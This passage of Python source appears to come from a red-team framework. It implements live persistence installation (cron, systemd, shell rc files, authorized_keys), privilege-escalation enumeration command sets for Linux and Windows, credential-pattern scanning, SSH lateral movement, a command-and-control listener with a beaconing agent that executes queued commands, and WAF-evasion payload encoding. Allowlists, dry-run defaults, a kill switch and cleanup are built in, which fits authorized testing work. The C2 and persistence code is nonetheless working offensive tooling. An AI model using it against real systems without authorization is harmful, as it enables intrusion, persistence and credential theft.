        return {"kind": kind, "path": str(target), "status": "planned",
                "already_present": already}
    if already:
        ctx.record(action, str(target), "executed",
                   "already present; no change")
        return {"kind": kind, "path": str(target),
                "status": "already-present"}
    if kind in ("cron", "systemd-user") and existed:
        backup = target.with_suffix(target.suffix + ".wr-backup")
        cleanup_id = ctx.cleanup.register(
            action, str(target),
            {"type": "restore_backup", "path": str(target),
             "backup": str(backup)})
        shutil.copyfile(target, backup)
        target.write_text(content, encoding="utf-8")
    elif kind in ("cron", "systemd-user"):
        cleanup_id = ctx.cleanup.register(
            action, str(target),
            {"type": "remove_file", "path": str(target)})
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    else:  # append a marked block to shell-rc / authorized_keys
        cleanup_id = ctx.cleanup.register(
            action, str(target),
            {"type": "remove_block", "path": str(target),
             "marker": _MARKER, "delete_if_empty": not existed})
        target.parent.mkdir(parents=True, exist_ok=True)
        with open(target, "a", encoding="utf-8") as fh:
            if existed and target.stat().st_size:
                fh.write("\n")
            fh.write(content)
    if kind == "authorized-keys":
        try:
            os.chmod(target.parent, 0o700)
            os.chmod(target, 0o600)
        except OSError:
            pass
    ctx.record(action, str(target), "executed",
               f"installed {kind}", cleanup_id)
    return {"kind": kind, "path": str(target), "status": "installed",
            "cleanup_id": cleanup_id}


def remove_persistence(ctx: LiveContext, root: str, kind: str) -> Dict[str, Any]:
    """Remove a mechanism installed by :func:`install_persistence`."""
    if kind not in PERSISTENCE_TYPES:
        raise ValueError(f"unknown persistence type {kind!r}")
    root_path = Path(root).expanduser()
    target = _persistence_path(root_path, kind)
    action = f"live_persistence_remove_{kind}"
    ctx.require(action, str(root_path), kind="path")
    if ctx.dry_run:
        ctx.record(action, str(target), "planned", f"would remove {kind}")
        return {"kind": kind, "path": str(target), "status": "planned"}
    if kind in ("cron", "systemd-user"):
        detail = _apply_inverse({"type": "remove_file", "path": str(target)})
    else:
        detail = _apply_inverse({"type": "remove_block", "path": str(target),
                                 "marker": _MARKER,
                                 "delete_if_empty": True})
    # Mark matching registry entries done so rollback does not repeat.
    for entry in ctx.cleanup.pending():
        if (entry.get("inverse") or {}).get("path") == str(target):
            entry["status"] = "done"
            entry["cleaned_at"] = _now()
    ctx.cleanup.save()
    ctx.record(action, str(target), "executed", detail)
    return {"kind": kind, "path": str(target), "status": "removed",
            "detail": detail}


_PRIVESC_COMMANDS_POSIX = {
    "identity": "id; hostname; uname -a",
    "sudo": "sudo -n -l 2>&1",
    "suid": "find /usr/bin /usr/sbin /bin /sbin -perm -4000 -type f 2>/dev/null | head -50",
    "capabilities": "getcap -r /usr/bin /usr/sbin 2>/dev/null | head -50",
    "writable": "find /etc /usr/local/bin -maxdepth 2 -writable 2>/dev/null | head -50",
    "docker": "ls -l /var/run/docker.sock 2>&1; id",
    "cron": "ls -la /etc/cron.d /etc/cron.daily 2>&1 | head -40",
}
# Back-compat alias (POSIX set was the only set before Windows support).
_PRIVESC_COMMANDS = _PRIVESC_COMMANDS_POSIX

_PRIVESC_COMMANDS_POWERSHELL = {
    "identity": "whoami; hostname; [Environment]::OSVersion.VersionString",
    "privileges": "whoami /priv",
    "groups": "whoami /groups",
    "admins": "net localgroup administrators",
    "services": (
        "Get-CimInstance Win32_Service | Where-Object { $_.PathName -and "
        "$_.PathName.Trim() -notmatch '^\"' -and "
        "$_.PathName.Trim() -match '\\s' } | "
        "ForEach-Object { $_.Name + ' :: ' + $_.PathName }"),
    "writable": (
        "icacls 'C:\\Program Files'; "
        "icacls 'C:\\Program Files (x86)'; "
        "icacls 'C:\\Windows\\System32'"),
    "alwaysinstallelevated": (
        "reg query 'HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows"
        "\\Installer' /v AlwaysInstallElevated; "
        "reg query 'HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows"
        "\\Installer' /v AlwaysInstallElevated"),
    "stored_credentials": "cmdkey /list",
    "scheduled_tasks": (
        "Get-ScheduledTask -ErrorAction SilentlyContinue | "
        "Where-Object { $_.Principal.RunLevel -eq 'Highest' } | "
        "ForEach-Object { $_.TaskPath + $_.TaskName }"),
}

_PRIVESC_COMMANDS_CMD = {
    "identity": "whoami & hostname & ver",
    "privileges": "whoami /priv",
    "groups": "whoami /groups",
    "admins": "net localgroup administrators",
    "writable": (
        'icacls "C:\\Program Files" & '
        'icacls "C:\\Program Files (x86)" & '
        'icacls "C:\\Windows\\System32"'),
    "alwaysinstallelevated": (
        'reg query "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows'
        '\\Installer" /v AlwaysInstallElevated & '
        'reg query "HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows'
        '\\Installer" /v AlwaysInstallElevated'),
    "stored_credentials": "cmdkey /list",
}


def _privesc_commands_for(session: BaseSession) -> Dict[str, str]:
    kind = getattr(session, "shell_kind", "posix")
    if kind == "powershell":
        return _PRIVESC_COMMANDS_POWERSHELL
    if kind == "cmd":
        return _PRIVESC_COMMANDS_CMD
    return _PRIVESC_COMMANDS_POSIX


_DANGEROUS_PRIVILEGES = (
    "SeImpersonatePrivilege", "SeAssignPrimaryTokenPrivilege",
    "SeDebugPrivilege", "SeBackupPrivilege", "SeRestorePrivilege",
    "SeTakeOwnershipPrivilege", "SeLoadDriverPrivilege",
    "SeCreateTokenPrivilege",
)


def parse_privesc_output(check: str, output: str) -> List[Finding]:
    findings: List[Finding] = []
    text = output or ""
    if check == "sudo":
        if "NOPASSWD" in text:
            findings.append(_finding(
                Severity.HIGH, "Passwordless sudo (live)",
                "sudo -l shows NOPASSWD entries on the live host.",
                evidence=text, check=check))
        elif "(ALL" in text or "(root)" in text:
            findings.append(_finding(
                Severity.MEDIUM, "Broad sudo rights (live)",
                "sudo -l shows broad command rights on the live host.",
                evidence=text, check=check))
    elif check == "suid":
        paths = [ln.strip() for ln in text.splitlines() if ln.strip()]
        interesting = [p for p in paths if any(
            k in p for k in ("python", "perl", "ruby", "find", "vim",
                             "nmap", "bash", "env", "awk", "less", "more"))]
        if interesting:
            findings.append(_finding(
                Severity.HIGH, "Interesting SUID binaries (live)",
                "SUID binaries with known escape potential: "
                + ", ".join(interesting[:10]),
                evidence=text, check=check))
        elif paths:
            findings.append(_finding(
                Severity.INFO, "SUID binaries present (live)",
                f"{len(paths)} SUID binaries enumerated live.",
                confidence="INFO", evidence=text, check=check))
    elif check == "capabilities" and "cap_" in text:
        findings.append(_finding(
            Severity.MEDIUM, "File capabilities present (live)",
            "Binaries carry Linux capabilities on the live host.",
            evidence=text, check=check))
    elif check == "writable":
        # Windows icacls output vs POSIX find output.
        if "icacls" in text.lower() or "BUILTIN\\" in text or \
                "NT AUTHORITY\\" in text or "Everyone:" in text:
            risky = []
            for line in text.splitlines():
                m = re.search(
                    r"(Everyone|BUILTIN\\Users|"
                    r"NT AUTHORITY\\Authenticated Users)\s*:(.*)$",
                    line.strip())
                if not m:
                    continue
                perms = re.findall(r"\(([^)]*)\)", m.group(2))
                if any(p in ("F", "M", "W") for p in perms):
                    risky.append(line.strip())
            if risky:
                findings.append(_finding(
                    Severity.HIGH, "Writable privileged paths (live)",
                    "Low-privilege principals can write to privileged "
                    "directories: " + "; ".join(risky[:10]),
                    evidence=text, check=check))
        else:
            paths = [ln.strip() for ln in text.splitlines() if ln.strip()]
            if paths:
                findings.append(_finding(
                    Severity.HIGH, "Writable privileged paths (live)",
                    "Writable paths under /etc or /usr/local/bin: "
                    + ", ".join(paths[:10]), evidence=text, check=check))
    elif check == "docker" and "docker.sock" in text and \
            "No such file" not in text:
        findings.append(_finding(
            Severity.HIGH, "Docker socket reachable (live)",
            "Docker socket present; group access is root-equivalent.",
            evidence=text, check=check))
    elif check == "identity" and text.strip():
        findings.append(_finding(
            Severity.INFO, "Live session identity",
            "Identity enumerated on the live host.",
            confidence="INFO", evidence=text, check=check))
    elif check == "privileges":
        enabled = [name for name in _DANGEROUS_PRIVILEGES
                   if re.search(re.escape(name) + r"\b[^\n]*\bEnabled\b",
                                text)]
        if enabled:
            findings.append(_finding(
                Severity.HIGH, "Dangerous token privileges enabled (live)",
                "Enabled privileges with known escalation paths: "
                + ", ".join(enabled), evidence=text, check=check))
    elif check == "groups":
        if "BUILTIN\\Administrators" in text:
            findings.append(_finding(
                Severity.HIGH, "Member of local Administrators (live)",
                "Current token is in BUILTIN\\Administrators.",
                evidence=text, check=check))
        else:
            notable = [g for g in ("BUILTIN\\Backup Operators",
                                   "BUILTIN\\Remote Desktop Users",
                                   "BUILTIN\\Server Operators",
                                   "BUILTIN\\Account Operators")
                       if g in text]
            if notable:
                findings.append(_finding(
                    Severity.MEDIUM, "Privileged group membership (live)",
                    "Token belongs to: " + ", ".join(notable),
                    evidence=text, check=check))
    elif check == "admins" and text.strip():
        findings.append(_finding(
            Severity.INFO, "Local administrators enumerated (live)",
            "Members of the local Administrators group listed.",
            confidence="INFO", evidence=text, check=check))
    elif check == "services":
        lines = [ln.strip() for ln in text.splitlines()
                 if "::" in ln and ln.strip()]
        if lines:
            findings.append(_finding(
                Severity.HIGH, "Unquoted service paths (live)",
                "Services with unquoted paths containing spaces: "
                + "; ".join(lines[:10]), evidence=text, check=check))
    elif check == "alwaysinstallelevated":
        if re.search(r"AlwaysInstallElevated\s+REG_DWORD\s+0x1\b", text):
            findings.append(_finding(
                Severity.HIGH, "AlwaysInstallElevated enabled (live)",
                "Windows Installer always installs elevated; MSI "
                "packages run as SYSTEM.", evidence=text, check=check))
    elif check == "stored_credentials":
        targets = re.findall(r"(?im)^\s*Target:\s*(.+)$", text)
        if targets:
            findings.append(_finding(
                Severity.MEDIUM, "Stored Windows credentials (live)",
                f"{len(targets)} credential(s) in Credential Manager: "
                + ", ".join(t.strip() for t in targets[:10]),
                evidence=text, check=check))
    elif check == "scheduled_tasks":
        lines = [ln.strip() for ln in text.splitlines() if ln.strip()]
        if lines:
            findings.append(_finding(
                Severity.INFO, "Highest-privilege scheduled tasks (live)",
                f"{len(lines)} task(s) run with highest privileges.",
                confidence="INFO", evidence=text, check=check))
    return findings


def run_privesc_checks(ctx: LiveContext, session: BaseSession, *,
                       checks: Optional[Sequence[str]] = None,
                       timeout: float = 30.0) -> ScanResult:
    """Execute privesc checks live through a managed session.

    The command set follows the session's shell dialect: POSIX for
    bash/sh and SSH, Windows sets for PowerShell/cmd/WinRM.
    """
    started = time.time()
    commands = _privesc_commands_for(session)
    if checks is None:
        checks = tuple(commands)
    findings: List[Finding] = []
    outputs: Dict[str, Any] = {}
    for check in checks:
        command = commands.get(check)
        if command is None:
            continue
        result = session.execute(command, timeout=timeout)
        outputs[check] = result.to_dict()
        if not result.dry_run:
            findings.extend(parse_privesc_output(
                check, result.stdout + "\n" + result.stderr))
    return ScanResult(scanner_name="live_privesc",
                      description="Live privilege-escalation checks",
                      scan_time=time.time() - started, findings=findings,
                      metadata={"live": True, "dry_run": ctx.dry_run,
                                "platform": getattr(session, "platform",
                                                    "posix"),
                                "shell_kind": getattr(session, "shell_kind",
                                                      "posix"),
                                "outputs": outputs})


_CRED_PATTERNS = [
    (re.compile(r"-----BEGIN (?:RSA |EC |OPENSSH |DSA )?PRIVATE KEY-----"),
     "private key"),
    (re.compile(r"(?i)\b(password|passwd|pwd)\s*[:=]\s*['\"]?([^\s'\"]{4,})"),
     "password assignment"),
    (re.compile(r"(?i)\b(api[_-]?key|secret|token)\s*[:=]\s*['\"]([^'\"]{8,})['\"]"),
     "api key / secret"),
    (re.compile(r"AKIA[0-9A-Z]{16}"), "AWS access key id"),
    (re.compile(r"(?i)aws_secret_access_key\s*[:=]\s*(\S{20,})"),
     "AWS secret access key"),
    (re.compile(r"gh[pousr]_[A-Za-z0-9]{20,}"), "GitHub token"),
]


def run_credential_audit(ctx: LiveContext, root: str, *,
                         max_files: int = 2000,
                         max_bytes: int = 262144) -> ScanResult:
    """Live credential-access audit of an allowlisted filesystem root.

    Values are never stored: findings carry a hash fingerprint only.
    """
    started = time.time()
    root_path = Path(root).expanduser()
    ctx.require("live_credential_audit", str(root_path), kind="path")
    findings: List[Finding] = []
    scanned = 0
    if not ctx.dry_run:
        for path in sorted(root_path.rglob("*")):
            if scanned >= max_files:
                break
            if not path.is_file() or path.is_symlink():
                continue
            try:
                if path.stat().st_size > max_bytes:
                    continue
                text = path.read_text(encoding="utf-8", errors="ignore")
            except OSError:
                continue
            scanned += 1
            for pattern, label in _CRED_PATTERNS:
                for match in pattern.finditer(text):
                    secret = match.group(match.lastindex or 0)
                    digest = hashlib.sha256(secret.encode()).hexdigest()[:12]
                    findings.append(_finding(
                        Severity.HIGH,
                        f"Credential material: {label} (live audit)",
                        f"{label} found under allowlisted root; value "
                        "redacted, fingerprint only.",
                        evidence=f"{path} sha256:{digest} len={len(secret)}",
                        file_path=str(path), kind=label,
                        fingerprint=digest))
                    break  # one finding per pattern per file
    ctx.record("live_credential_audit", str(root_path),
               "planned" if ctx.dry_run else "executed",
               f"{scanned} file(s), {len(findings)} finding(s)")
    return ScanResult(scanner_name="live_credential_audit",
                      description="Live credential-access audit (redacted)",
                      scan_time=time.time() - started, findings=findings,
                      metadata={"live": True, "dry_run": ctx.dry_run,
                                "files_scanned": scanned})


def run_lateral_ssh(ctx: LiveContext, host: str, *, user: str = "",
                    port: int = 22, key_path: str = "",
                    command: str = "id; hostname",
                    transport_fn: Optional[TransportFn] = None,
                    timeout: float = 30.0) -> ScanResult:
    """Lateral movement: SSH to an allowlisted host with provided key."""
    started = time.time()
    session = SSHSession(ctx, host, user=user, port=port,
                         key_path=key_path, transport_fn=transport_fn)
    result = session.execute(command, timeout=timeout)
    findings: List[Finding] = []
    if not result.dry_run and result.exit_code == 0:
        findings.append(_finding(
            Severity.HIGH, f"Lateral movement succeeded: {host}",
            "SSH session established to allowlisted host with provided "
            "credentials/key.", evidence=result.stdout, url=f"ssh://{host}",
            host=host, user=user))
    elif not result.dry_run:
        findings.append(_finding(
            Severity.INFO, f"Lateral movement failed: {host}",
            "SSH attempt to allowlisted host did not succeed.",
            confidence="INFO", evidence=result.stderr or result.stdout,
            url=f"ssh://{host}", host=host, user=user))
    return ScanResult(scanner_name="live_lateral_ssh",
                      description="SSH lateral movement (allowlisted)",
                      scan_time=time.time() - started, findings=findings,
                      metadata={"live": True, "dry_run": ctx.dry_run,
                                "result": result.to_dict()})


# ---------------------------------------------------------------------------
# C2 lab lane: operator listener + agent for own lab hosts
# ---------------------------------------------------------------------------

def _is_loopback_or_private(host: str) -> bool:
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_loopback or ip.is_private
    except ValueError:
        return host.lower() in ("localhost",)


class C2Listener:
    """Operator-controlled lab listener.

    Binds loopback/private only, and only when that address is on the
    allowlist.  Agents authenticate with a shared token (compared in
    constant time); tasks are queued per agent and results recorded.
    Detection hooks fire on every beacon/task/result for validation.
    """

    def __init__(self, ctx: LiveContext, *, host: str = "127.0.0.1",
                 port: int = 0, token: str = "",
                 detection_hooks: Sequence[Callable[[Dict[str, Any]], None]] = (),
                 ) -> None:
        self.ctx = ctx
        self.host = host
        self.port = int(port or 0)
        self.token = token or secrets.token_hex(16)
        self.hooks = list(detection_hooks)
        self.agents: Dict[str, Dict[str, Any]] = {}
        self.tasks: Dict[str, List[Dict[str, Any]]] = {}
        self.results: List[Dict[str, Any]] = []
        self.events: List[Dict[str, Any]] = []
        self._server: Optional[ThreadingHTTPServer] = None
        self._thread: Optional[threading.Thread] = None
        self._lock = threading.Lock()

    def _emit(self, event: Dict[str, Any]) -> None:
        event = {"at": _now(), **event}
        self.events.append(event)
        for hook in self.hooks:
            try:
                hook(event)
            except Exception:
                pass

    def queue_task(self, agent_id: str, command: str) -> str:
        self.ctx.require("live_c2_queue_task", self.host)
        task = {"id": uuid.uuid4().hex[:10], "command": command,
                "queued_at": _now(), "status": "queued"}
        with self._lock:
            self.tasks.setdefault(agent_id, []).append(task)
        self.ctx.record("live_c2_queue_task", self.host,
                        "planned" if self.ctx.dry_run else "executed",
                        f"agent={agent_id} task={task['id']}")
        return task["id"]

    def start(self) -> str:
        self.ctx.require("live_c2_listener", self.host)
        if not _is_loopback_or_private(self.host):
            raise self.ctx._deny(
                "live_c2_listener", self.host,
                "listener binds loopback/private allowlisted addresses only")
        if self.ctx.dry_run:
            self.ctx.record("live_c2_listener", self.host, "planned",
                            "would start lab listener")
            return f"http://{self.host}:{self.port}"
        listener = self

        class Handler(BaseHTTPRequestHandler):
            def _auth_ok(self) -> bool:
                given = self.headers.get("X-WebRipper-Token", "")
                return secrets.compare_digest(given, listener.token)

            def _send(self, code: int, payload: Dict[str, Any]) -> None:
                body = json.dumps(payload).encode()
                self.send_response(code)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_POST(self):  # noqa: N802
                if not self._auth_ok():
                    listener._emit({"type": "auth_failure",
                                    "path": self.path,
                                    "client": self.client_address[0]})
                    return self._send(401, {"error": "unauthorized"})
                length = int(self.headers.get("Content-Length") or 0)
                try:
                    data = json.loads(self.rfile.read(length) or b"{}")
                except ValueError:
                    data = {}
                agent_id = str(data.get("agent_id") or "unknown")
                if self.path == "/beacon":
                    with listener._lock:
                        agent = listener.agents.setdefault(
                            agent_id, {"first_seen": _now(), "beacons": 0})
                        agent["beacons"] += 1
                        agent["last_seen"] = _now()
                        agent["host"] = str(data.get("host") or "")
                        pending = [t for t in listener.tasks.get(agent_id, [])
                                   if t["status"] == "queued"]
                        task = pending[0] if pending else None
                        if task:
                            task["status"] = "dispatched"
                    listener._emit({"type": "beacon", "agent_id": agent_id,
                                    "task": task["id"] if task else None})
                    return self._send(200, {"task": task})
                if self.path == "/result":
                    with listener._lock:
                        listener.results.append(
                            {"agent_id": agent_id, "at": _now(), **data})
                        for task in listener.tasks.get(agent_id, []):
                            if task["id"] == data.get("task_id"):
                                task["status"] = "completed"
                    listener._emit({"type": "result", "agent_id": agent_id,
                                    "task_id": data.get("task_id")})
                    return self._send(200, {"ok": True})
                return self._send(404, {"error": "not found"})

            def log_message(self, *args):  # silence
                pass

        self._server = ThreadingHTTPServer((self.host, self.port), Handler)
        self.port = self._server.server_address[1]
        self._thread = threading.Thread(target=self._server.serve_forever,
                                        daemon=True)
        self._thread.start()
        self.ctx.record("live_c2_listener", self.host, "executed",
                        f"listening on {self.host}:{self.port}")
        return f"http://{self.host}:{self.port}"

    def stop(self) -> None:
        if self._server is not None:
            self._server.shutdown()
            self._server.server_close()
            self._server = None
            self.ctx.record("live_c2_listener", self.host, "executed",
                            "listener stopped")

    def to_dict(self) -> Dict[str, Any]:
        return {"host": self.host, "port": self.port,
                "agents": self.agents, "results": self.results,
                "events": self.events,
                "tasks": {k: list(v) for k, v in self.tasks.items()}}


class C2Agent:
    """Lab agent: beacons only to an allowlisted controller.

    Refuses non-allowlisted controllers and non-loopback/private
    controllers outright.  Tasks run through a managed local session,
    so they inherit recording, timeouts, audit and the kill switch.
    """

    def __init__(self, ctx: LiveContext, controller_url: str, *,
                 agent_id: str = "lab-agent", token: str = "",
                 interval: float = 5.0, jitter: float = 0.2,
                 session: Optional[BaseSession] = None) -> None:
        self.ctx = ctx
        self.controller_url = controller_url.rstrip("/")
        self.agent_id = agent_id
        self.token = token
        self.interval = float(interval)
        self.jitter = float(jitter)
        self.session = session
        self.beacons = 0
        self.tasks_run = 0

    def _check_controller(self) -> str:
        host = _host_of(self.controller_url)
        self.ctx.require("live_c2_agent", host)
        if not _is_loopback_or_private(host):
            raise self.ctx._deny(
                "live_c2_agent", host,
                "agent refuses non-loopback/private controllers")
        return host

    def _post(self, path: str, payload: Dict[str, Any]) -> Dict[str, Any]:
        req = urllib.request.Request(
            self.controller_url + path,
            data=json.dumps(payload).encode(), method="POST",
            headers={"Content-Type": "application/json",
                     "X-WebRipper-Token": self.token,
                     "User-Agent": "WebRipper-LabAgent/1.0"})
        with _direct_open(req, timeout=10) as resp:
            return json.loads(resp.read() or b"{}")

    def beacon_once(self) -> Dict[str, Any]:
        host = self._check_controller()
        if self.ctx.dry_run:
            self.ctx.record("live_c2_agent", host, "planned",
                            "would beacon to allowlisted controller")
            return {"dry_run": True, "task": None}
        self.ctx.kill_switch.check("live_c2_agent")
        reply = self._post("/beacon", {"agent_id": self.agent_id,
                                       "host": socket.gethostname()})
        self.beacons += 1
        task = reply.get("task")
        self.ctx.record("live_c2_agent", host, "executed",
                        f"beacon {self.beacons}, task="
                        f"{task['id'] if task else 'none'}")
        if task:
            self._run_task(task)
        return reply

    def _run_task(self, task: Dict[str, Any]) -> None:
        command = str(task.get("command") or "")
        if self.session is None:
            self.session = LocalSession(self.ctx)
        result = self.session.execute(command, timeout=60.0)
        self.tasks_run += 1
        self._post("/result", {"agent_id": self.agent_id,
                               "task_id": task.get("id"),
                               "exit_code": result.exit_code,
                               "stdout": _redact_text(result.stdout),
                               "stderr": _redact_text(result.stderr)})

    def run(self, cycles: int = 1) -> Dict[str, Any]:
        for i in range(max(1, cycles)):
            self.beacon_once()
            if i + 1 < cycles:
                delay = self.interval * (
                    1.0 + random.uniform(-self.jitter, self.jitter))
                time.sleep(max(0.0, delay))
        return {"agent_id": self.agent_id, "beacons": self.beacons,
                "tasks_run": self.tasks_run,
                "controller": self.controller_url}


def evaluate_detection(events: Sequence[Dict[str, Any]],
                       logs: Sequence[Any]) -> Dict[str, Any]:
    """Would provided logs/alerts catch this live beacon pattern?"""
    from .universal import evaluate_beacon_detection
    shaped = [{"at": i, "path": "/beacon",
               "user_agent": "WebRipper-LabAgent/1.0"}
              for i, e in enumerate(events) if e.get("type") == "beacon"]
    return evaluate_beacon_detection(shaped, logs)


# ---------------------------------------------------------------------------
# Live evasion delivery
# ---------------------------------------------------------------------------

def encoding_chains(payload: str) -> List[Dict[str, str]]:
    """Single + chained encodings for filter/WAF measurement."""
    variants = list(evasion_variants(payload))
    seen = {v["value"] for v in variants}
    chains = [
        ("url+html", "".join(f"&#{ord(c)};" for c in
                             urllib.parse.quote(payload, safe=""))),
        ("base64+url", urllib.parse.quote(
            base64.b64encode(payload.encode()).decode(), safe="")),
        ("case+comment", payload.swapcase().replace(" ", "/**/")),
        ("double-url+case", urllib.parse.quote(
            urllib.parse.quote(payload.swapcase(), safe=""), safe="")),
        ("hex-entity", "".join(f"&#x{ord(c):x};" for c in payload)),
    ]
    for name, value in chains:
        if value not in seen:
            variants.append({"name": name, "value": value})
            seen.add(value)
    return variants


def run_live_evasion(ctx: LiveContext, target_url: str, *,
                     payload: str = "webripper-evasion-probe",
                     param: str = "q", method: str = "GET",
                     timeout: float = 5.0) -> ScanResult:
    """Deliver encoding variants live to an allowlisted WAF/filter."""
    started = time.time()
    host = _host_of(target_url)
    ctx.require("live_evasion", host)
    results: List[Dict[str, Any]] = []
    for variant in encoding_chains(payload):
        ctx.kill_switch.check("live_evasion")
        if ctx.dry_run:
            results.append({**variant, "blocked": None, "detail": "dry-run"})
            continue
        blocked: Optional[bool] = None
        detail = ""
        try:
            if method.upper() == "POST":
                req = urllib.request.Request(
                    target_url,
                    data=urllib.parse.urlencode(
                        {param: variant["value"]}).encode(),
                    method="POST",
                    headers={"User-Agent": "WebRipper-EvasionLive/1.0"})
            else:
                sep = "&" if "?" in target_url else "?"
                url = (f"{target_url}{sep}{param}="
                       f"{urllib.parse.quote(variant['value'], safe='')}")
                req = urllib.request.Request(
                    url, headers={"User-Agent": "WebRipper-EvasionLive/1.0"})
            with _direct_open(req, timeout=timeout) as resp:
                body = resp.read(4096).decode(errors="ignore")
                blocked = resp.status in (403, 406, 429) or \
                    "blocked" in body.lower()
                detail = f"HTTP {resp.status}"
        except urllib.error.HTTPError as exc:
            blocked = exc.code in (403, 406, 429)
            detail = f"HTTP {exc.code}"
        except Exception as exc:
            blocked, detail = None, f"error: {exc}"
        results.append({**variant, "blocked": blocked, "detail": detail})
    decided = [r for r in results if r["blocked"] is not None]
    passed = [r for r in decided if not r["blocked"]]
    rate = (len(passed) / len(decided)) if decided else None
    findings: List[Finding] = []
    if decided:
        findings.append(_finding(
            Severity.MEDIUM if passed else Severity.INFO,
            "Live filter evasion results",
            f"{len(passed)}/{len(decided)} encoding variant(s) passed "
            f"the allowlisted filter live; pass rate "
            f"{round(rate, 3) if rate is not None else None}.",
            evidence=", ".join(
                f"{r['name']}={'blocked' if r['blocked'] else 'passed'}"
                for r in decided),
            url=target_url, variants=results, pass_rate=rate))
    ctx.record("live_evasion", host,
               "planned" if ctx.dry_run else "executed",
               f"pass_rate={rate}")
    return ScanResult(scanner_name="live_evasion",
                      description="Live WAF/filter evasion delivery",
                      scan_time=time.time() - started, findings=findings,
                      metadata={"live": True, "dry_run": ctx.dry_run,
                                "variants": results, "pass_rate": rate})


# ---------------------------------------------------------------------------
# Orchestration from settings
# ---------------------------------------------------------------------------

def context_from_settings(settings: Any,
                          approval_gate: Any = None) -> LiveContext:
    allowlist = TargetAllowlist.parse(
        getattr(settings, "live_allowlist", "") or
        getattr(settings, "scope_hosts", "") or "")
    return LiveContext(
        redteam=bool(getattr(settings, "redteam", False)) or
        str(getattr(settings, "mode", "")).lower() == "redteam",
        authorized=bool(getattr(settings, "authorized", False)),
        allowlist=allowlist,
        dry_run=not bool(getattr(settings, "live_execute", False)),
        approval_gate=approval_gate,
        audit=AuditLog(path=getattr(settings, "audit_log_path", "") or ""),
        kill_switch=KillSwitch(
            path=getattr(settings, "kill_switch_file", "") or "",
            engaged=bool(getattr(settings, "kill_switch", False))),
        cleanup=CleanupRegistry(
            path=getattr(settings, "live_cleanup_registry", "") or ""),
        decider=getattr(settings, "approval_decider", "operator") or "operator",
    )


def run_live_redteam(settings: Any,
                     approval_gate: Any = None) -> Dict[str, Any]:
    """Run enabled live actions; denials recorded, never crash the run."""
    if not getattr(settings, "live_redteam", False) and \
            not getattr(settings, "live_cleanup", False):
        return {}
    ctx = context_from_settings(settings, approval_gate)
    results: List[ScanResult] = []
    denied: List[str] = []
    actions = [a.strip().lower() for a in
               str(getattr(settings, "live_actions", "") or "").split(",")
               if a.strip()] or ["session", "privesc"]
    root = getattr(settings, "live_root", "") or \
        getattr(settings, "snapshot_dir", "") or ""
    host = getattr(settings, "live_host", "") or ""
    session_type = str(getattr(settings, "live_session_type", "local")
                       or "local").lower()
    manager = SessionManager(ctx)
    session: Optional[BaseSession] = None

    def make_session() -> BaseSession:
        nonlocal session
        if session is not None:
            return session
        ledger = getattr(settings, "_traffic_ledger", None)
        recording = getattr(settings, "live_recording_path", "") or ""
        if session_type == "ssh":
            session = SSHSession(
                ctx, host, user=getattr(settings, "live_user", "") or "",
                port=int(getattr(settings, "live_ssh_port", 22) or 22),
                key_path=getattr(settings, "live_ssh_key", "") or "",
                ledger=ledger, recording_path=recording)
        elif session_type == "winrm":
            session = WinRMSession(
                ctx, host, user=getattr(settings, "live_user", "") or "",
                ledger=ledger, recording_path=recording)
        else:
            session = LocalSession(ctx, cwd=root, ledger=ledger,
                                   recording_path=recording)
        manager.add(session)
        return session

    def _run(name: str, fn: Callable[[], Optional[ScanResult]]) -> None:
        try:
            out = fn()
            if out is not None:
                results.append(out)
        except (PermissionError, KillSwitchEngaged, ValueError,
                NotImplementedError) as exc:
            denied.append(f"{name}: {exc}")

    try:
        if getattr(settings, "live_cleanup", False):
            _run("cleanup", lambda: _cleanup_result(ctx))
        if "session" in actions:
            command = getattr(settings, "live_command", "") or \
                _default_live_command(session_type)
            _run("session", lambda: _session_result(ctx, make_session(),
                                                    command))
        if "privesc" in actions:
            _run("privesc", lambda: run_privesc_checks(ctx, make_session()))
        if "credentials" in actions and root:
            _run("credentials", lambda: run_credential_audit(ctx, root))
        if "persistence" in actions and root:
            kinds = [k.strip() for k in str(
                getattr(settings, "live_persistence_types", "") or
                "cron").split(",") if k.strip()]
            _run("persistence", lambda: _persistence_result(
                ctx, root, kinds,
                command=getattr(settings, "live_persistence_command", "")
                or "echo webripper-live",
                public_key=getattr(settings, "live_public_key", "") or ""))
        if "lateral" in actions and host:
            _run("lateral", lambda: run_lateral_ssh(
                ctx, host, user=getattr(settings, "live_user", "") or "",
                port=int(getattr(settings, "live_ssh_port", 22) or 22),
                key_path=getattr(settings, "live_ssh_key", "") or ""))
        if "c2" in actions:
            _run("c2", lambda: _c2_result(settings, ctx))
        if "evasion" in actions:
            target = getattr(settings, "evasion_target_url", "") or ""
            if target:
                _run("evasion", lambda: run_live_evasion(
                    ctx, target,
                    payload=getattr(settings, "evasion_payload", "")
                    or "webripper-evasion-probe"))
    finally:
        manager.close_all()

    findings = [f for r in results for f in r.findings]
    return {"live": True, "dry_run": ctx.dry_run, "execute": ctx.execute,
            "actions": [a.to_dict() for a in ctx.actions],
            "cleanup": ctx.cleanup.to_dict(),
            "sessions": manager.to_dict(),
            "denied": denied,
            "audit_log": ctx.audit.to_dict(),
            "kill_switch_engaged": ctx.kill_switch.engaged,
            "findings": len(findings),
            "scan_results": results}


def _session_result(ctx: LiveContext, session: BaseSession,
                    command: str) -> ScanResult:
    result = session.execute(command)
    findings = []
    if not result.dry_run:
        findings.append(_finding(
            Severity.INFO, "Live session command executed",
            f"Command executed via {session.transport} session.",
            confidence="INFO", evidence=result.stdout,
            command=command, exit_code=result.exit_code))
    return ScanResult(scanner_name="live_session",
                      description="Managed live shell session",
                      findings=findings,
                      metadata={"live": True, "dry_run": ctx.dry_run,
                                "result": result.to_dict(),
                                "recording": session.recording})


def _persistence_result(ctx: LiveContext, root: str, kinds: Sequence[str],
                        *, command: str, public_key: str) -> ScanResult:
    outcomes = [install_persistence(ctx, root, kind, command=command,
                                    public_key=public_key)
                for kind in kinds]
    findings = [_finding(
        Severity.HIGH if o["status"] == "installed" else Severity.INFO,
        f"Live persistence {o['status']}: {o['kind']}",
        "Persistence mechanism "
